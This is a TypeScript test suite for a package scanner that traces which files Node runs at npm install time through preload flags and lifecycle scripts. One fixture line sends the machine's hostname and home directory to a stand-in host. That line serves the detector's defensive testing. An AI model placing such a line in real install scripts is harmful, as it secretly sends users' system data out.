import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { importExample } from './helpers/embedded-fixture.js';
import { makeTarball } from './helpers/package-tarball.js';

type Files = Record<string,string>;
const target = 'launch.cjs';
function archive(script: string | Files, entry: string, files: Files = {}) {
  const manifest = { main:'absent.cjs',scripts:typeof script==='string'?{install:script}:script };
  return makeTarball(Object.entries({'package.json':JSON.stringify(manifest),[target]:entry,...files})
    .map(([file,content])=>({path:'package/'+file,content})));
}
const scan = (...args: Parameters<typeof archive>) => analyzePackageTarball(archive(...args));
const flow = (...args: Parameters<typeof archive>) => scan(...args).findings.find(x=>x.startupFlow)?.startupFlow;
const wrap = (expr: string) => 'if('+expr+'){\n'+importExample+'\n}';
const show = 'const os=require("os");fetch("https://demo.invalid",{method:"POST",body:JSON.stringify([os.hostname(),os.homedir()])});';

describe('bounded Node startup commands', () => {
  it('selects static arguments without interpreting late flags as preloads', async () => {
    const body = wrap('process.argv.length===5 && process.argv[2]==="one two" && process.argv.includes("--check")');
    const script = 'node --no-warnings --enable-source-maps -- ./launch.cjs "one two" --check privateMarker';
    const bytes = archive(script,body);
    assert.deepEqual(await scanPackageTarball(bytes),analyzePackageTarball(bytes));
    assert.equal(flow(script,body)?.phase,'install');
    assert.doesNotMatch(JSON.stringify(flow(script,body)),/one two|privateMarker|--check/);
    assert.equal(flow(script.replace('--check','--other'),body),undefined);
    assert.equal(flow(script.replace('"one two"','one two'),body),undefined);
    assert.equal(flow('node launch.cjs --require ./lib.cjs','',{'lib.cjs':importExample}),undefined);
    assert.ok(flow('node launch.cjs --flag || echo fallback',wrap('require("process").argv[2]==="--flag"')));
    assert.ok(flow('node ".hidden.cjs"','',{'.hidden.cjs':importExample}));
  });

  it('runs CommonJS before import preloads, honors cache identity and distinguishes main', () => {
    const spec = 'node --import=./lib.mjs --require ./first.cjs -r ./first.cjs launch.cjs';
    const files = {'store.cjs':'module.exports={log:""}',
      'first.cjs':'if(require.main===undefined)require("./store.cjs").log+="R"',
      'lib.mjs':'import s from "./store.cjs";await 1;s.log+="I"'};
    const command = wrap('require.main===module && require("./store.cjs").log==="RI"');
    const result = scan(spec,command,files);
    assert.equal(result.summary.startupAnalysis?.parsedFiles,4);
    assert.equal(flow(spec,command,files)?.phase,'install');
    assert.equal(flow(spec,command.replace('RI','RRI'),files),undefined);
    assert.equal(flow(spec,command.replace('RI','IR'),files),undefined);
    assert.ok(flow('node --require=./first.cjs launch.cjs','',{'first.cjs':wrap('require.main!==module')}));
    assert.equal(flow('node -r ./first.cjs launch.cjs','',{'first.cjs':wrap('require.main===module')}),undefined);
    assert.equal(flow('node -r ./launch.cjs launch.cjs',wrap('require.main===module')),undefined);
    assert.deepEqual(flow('node --import ./lib.mjs launch.cjs','',{'lib.mjs':importExample})?.startupPath,['package/lib.mjs']);
  });

  it('shares one global object per launch without leaking into other lifecycle phases', () => {
    const code = 'if(global.ready===7){'+show+'}', files = {'pre.cjs':'globalThis.ready=7;'};
    assert.ok(flow('node -r ./pre.cjs launch.cjs',code,files));
    assert.equal(flow({preinstall:'node pre.cjs',install:'node launch.cjs'},code,files),undefined);
    assert.equal(flow('node -r ./pre.cjs launch.cjs',show,{'pre.cjs':'globalThis.fetch=()=>{}'}),undefined);
    assert.equal(flow('node -r ./pre.cjs launch.cjs',code,{'pre.cjs':'const ready=7'}),undefined);
    assert.ok(flow('node -r ./pre.cjs launch.cjs',show,{'pre.cjs':'const fetch=()=>{}'}));
    assert.equal(flow('node -r ./pre.cjs launch.cjs',show,{'pre.cjs':'process.exit(0)'}),undefined);
    assert.equal(flow('node --import ./pre.mjs launch.cjs',show,{'pre.mjs':'await Promise.reject(0)'}),undefined);
  });

  it('observes the tick boundary before ESM loading and the microtask following an import', () => {
    const files = { 'pre.cjs':'process.n=0;process.nextTick(()=>process.n=1);queueMicrotask(()=>process.n=2);',
      'esm.mjs':'queueMicrotask(()=>process.n=3);process.nextTick(()=>process.n=4)' };
    assert.ok(flow('node -r ./pre.cjs launch.cjs',wrap('process.n===0'),files));
    assert.ok(flow('node -r ./pre.cjs main.mjs','',{...files,'main.mjs':wrap('process.n===2')}));
    assert.ok(flow('node --import ./esm.mjs launch.cjs',wrap('process.n===3'),files));
    assert.equal(flow('node --import ./esm.mjs launch.cjs',wrap('process.n===4'),files),undefined);
  });

  it('rejects ambiguous, missing or nonlocal preloads and unsupported switches', () => {
    for (const script of [
      'echo ready && node launch.cjs','fixture || node launch.cjs','node --check launch.cjs',
      'node --test launch.cjs','node --help launch.cjs','node --loader ./one.mjs launch.cjs',
      'node -r ../outer.cjs launch.cjs','node --require package-name launch.cjs',
      'node --import /outer.mjs launch.cjs','node --import ./node_modules/lib/a.mjs launch.cjs',
      'node --import=./x.mjs?escaped launch.cjs', 'node --require ./pre.mjs launch.cjs',
      'node --import ./pre.mjs','node --require ./launch.cjs','node --import ./a.mjs"b" launch.cjs',
      'node --require $variable launch.cjs','node --no-warnings launch.cjs $(other)',
      'node --require ./missing.cjs launch.cjs','node -r ./bad.cjs launch.cjs',
    ]) assert.equal(flow(script,importExample,{'pre.mjs':importExample,'bad.cjs':'function('}),undefined,script);
    const gap = scan('node -r ./missing.cjs launch.cjs',importExample).summary.startupAnalysis?.reviews;
    assert.equal(gap?.[0]?.reason,'missing-entry');
    const duplicate = scan('node -r ./pre.cjs launch.cjs',importExample,{'pre.cjs':'','PRE.cjs':''});
    assert.equal(duplicate.summary.startupAnalysis?.reviews[0]?.reason,'missing-entry');
    assert.equal(flow('node '+'-r ./a.cjs '.repeat(7)+'launch.cjs',importExample,{'a.cjs':''}),undefined);
  });
});
